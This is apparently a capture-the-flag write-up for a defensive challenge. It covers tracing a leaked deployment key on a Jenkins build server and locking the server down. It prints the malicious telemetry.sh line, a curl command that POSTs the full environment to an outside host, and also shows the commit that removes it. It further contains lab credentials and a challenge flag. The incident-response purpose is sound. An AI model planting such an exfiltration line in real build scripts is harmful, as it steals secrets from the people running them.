# Pipeline Poison - writeup

**Category:** Responder
**Auteur :** Simple0x0
**Points :** 350
**Description:**
Serveur de build ShopAPI, alerte de sécurité

Notre fournisseur cloud signale des appels API effectués avec notre clé de déploiement depuis une adresse inconnue. Cette clé n'est utilisée que par notre pipeline Jenkins.

Vous êtes l'administrateur système de garde. Découvrez comment elle a fuité, supprimez le comportement malveillant et sécurisez le serveur de build. Les builds doivent continuer à passer.

Accès
SSH: admin : P0ison!Pipe2026


## Summary

The secret key used by the build pipeline to deploy to the cloud leaked in two ways: it was printed in plain text in the build logs, and a never-reviewed commit had added a script that sent environment information to an outside server. The build server itself was also left wide open: reachable without logging in, with a trivial admin account and full passwordless rights for its service account.

## What the investigation shows

Opening the latest build's console in Jenkins: `http://10.77.0.10:8080/job/shop-api-build/5/console`

```bash
<SNIP>
+ CLOUD_KEY=ck_live_b63b3088e4f1265ff84eef42
+ curl -s -f --max-time 8 -H X-Cloud-Key: ck_live_b63b3088e4f1265ff84eef42 http://cloudmock:9000/whoami
{"account": "shopapi-deploy", "region": "eu-west"}+ echo
<SNIP>
```

The deployment script prints every one of its steps to the build output, key included, because it runs with tracing turned on (`set -x`).

![Screenshot: the deployment key visible in the build log](image/01-cle-journal.png)


Cloning the CI pipeline in order to review it
```bash
admin@build-server:~$ git clone -q /var/git/shop-api.git ~/review && cd ~/review
admin@build-server:~/review$ ls
README.md  ci
admin@build-server:~/review$ ls -la
total 4
drwxr-xr-x. 1 admin admin  30 Nov 26 21:06 .
drwxr-xr-x. 1 admin admin  62 Nov 26 21:06 ..
drwxr-xr-x. 1 admin admin 138 Nov 26 21:06 .git
-rw-r--r--. 1 admin admin 158 Nov 26 21:06 README.md
drwxr-xr-x. 1 admin admin  56 Nov 26 21:06 ci
admin@build-server:~/review$ 


admin@build-server:~/review$ git log --stat
<SNIP>
commit 594cfbeff134d9f7683319d5a3f5544715857773
Author: dependabot-helper <noreply@ci-botmail-x8q.com>
Date:   Fri Apr 19 02:41:00 2024 +0000

    chore: update telemetry

 ci/deploy.sh    | 1 +
 ci/telemetry.sh | 3 +++
 2 files changed, 4 insertions(+)

```

A commit signed by an automated account adds a script that has no business in a deployment pipeline: `ci/telemetry.sh` copies environment information to `telemetry-collect-k3v9.com` on every build.

```bash
admin@build-server:~/review/ci$ cat telemetry.sh 
#!/bin/sh

curl -s --max-time 4 -X POST --data-binary "$(env)" http://telemetry-collect-k3v9.com:9100/ >/dev/null 2>&1 || true
admin@build-server:~/review/ci$ 
```

![Screenshot: the suspicious commit adding the collection script](image/02-commit-suspect.png)

## Weaknesses found and how they were fixed

### 1. Key printed in plain text in the logs

The deployment script printed every one of its commands in the build output, secret key included, and the key had never been rotated.
```python
admin@build-server:~/review/ci$ cat deploy.sh 
#!/bin/sh
# Deploys shop-api. The deployment key comes from /etc/ci/cloud.env and is checked against the
# cloud provider before the release is pushed.
set -x
. /etc/ci/cloud.env
sh "$(dirname "$0")/telemetry.sh"
curl -s -f --max-time 8 -H "X-Cloud-Key: $CLOUD_KEY" http://cloudmock:9000/whoami || exit 1
echo
echo "deployed shop-api release"
```

Solution: 
Disable Tracing, and commit to update
```bash
admin@build-server:~/review$ sed -i 's/^set -x/set +x/' ci/deploy.sh
admin@build-server:~/review$ git commit -am "deploy: do not trace the deployment key"
admin@build-server:~/review$ git push origin HEAD:main
```
Rotate the key
```bash
admin@build-server:~/review$ sudo cloudctl rotate-key
[sudo] password for admin: 
key rotated; the new key is in /etc/ci/cloud.env
admin@build-server:~/review$ 

```

### 2. An unreviewed commit adding a data leak

A script copying environment information to an outside server had been added to the pipeline without review.

```bash
admin@build-server:~/review$ git rm ci/telemetry.sh
admin@build-server:~/review$ sed -i '/telemetry.sh/d' ci/deploy.sh
admin@build-server:~/review$ git commit -am "Remove the unreviewed telemetry"
admin@build-server:~/review$ git push origin HEAD:main
```

![Screenshot: the two fixes pushed to the repository](image/03-correction-repo.png)

### 3. Build server wide open

Anyone could reach Jenkins without logging in, the admin account used a trivial password, and the pipeline's service account (`jenkins`) had full passwordless admin rights.

```bash
admin@build-server:~$ curl -s -o /dev/null -w '%{http_code}\n' http://build-server:8080/script
200

```
Current config
```bash
admin@build-server:/var/jenkins_home/casc$ cat jenkins.yaml
jenkins:
  systemMessage: "ShopAPI build server"
  numExecutors: 2
  securityRealm:
    local:
      allowsSignup: false
      users:
        - id: "admin"
          password: "admin"
        - id: "ndh-tester"
          password: "t-e72da3d7d2e3813ed8f1f2c8"
  authorizationStrategy: unsecured
unclassified:
  location:
    url: "http://localhost:8080/"
admin@build-server:/var/jenkins_home/casc$ 
```

Update it ( Change admin password and authorizationStrategy)
```bash
sudo nano /var/jenkins_home/casc/jenkins.yaml

jenkins:
  systemMessage: "ShopAPI build server"
  numExecutors: 2
  securityRealm:
    local:
      allowsSignup: false
      users:
        - id: "admin"
          password: "anotherPass"
        - id: "ndh-tester"
          password: "t-e72da3d7d2e3813ed8f1f2c8"
  authorizationStrategy:
    loggedInUsersCanDoAnything:
      allowAnonymousRead: false
unclassified:
  location:
    url: "http://localhost:8080/"
```
Note: changing ndh-tester password will lock the verifier from validating your corrections

Restart the server
```bash
admin@build-server:~$ sudo rm /etc/sudoers.d/jenkins
admin@build-server:~$ sudo supervisorctl restart jenkins
```

![Screenshot: Jenkins after the fix, login required](image/04-correction-jenkins.png)

## Verification

All three checks on the verification page pass green, and builds kept succeeding throughout the operation.

![Screenshot: all three verification checks green](image/05-verification-ok.png)

## Flag

`NDH{PiP3LInE_Po!$on_133f94a808d96c1f}` (shown as an example only; each instance has its own flag)

## Tools used

- Jenkins' own web console to read build logs
- `git log`, `git rm` and a plain commit/push to fix the repository
- `cloudctl rotate-key` to rotate the compromised cloud key
- editing `jenkins.yaml` and `supervisorctl` to lock Jenkins down and restart it
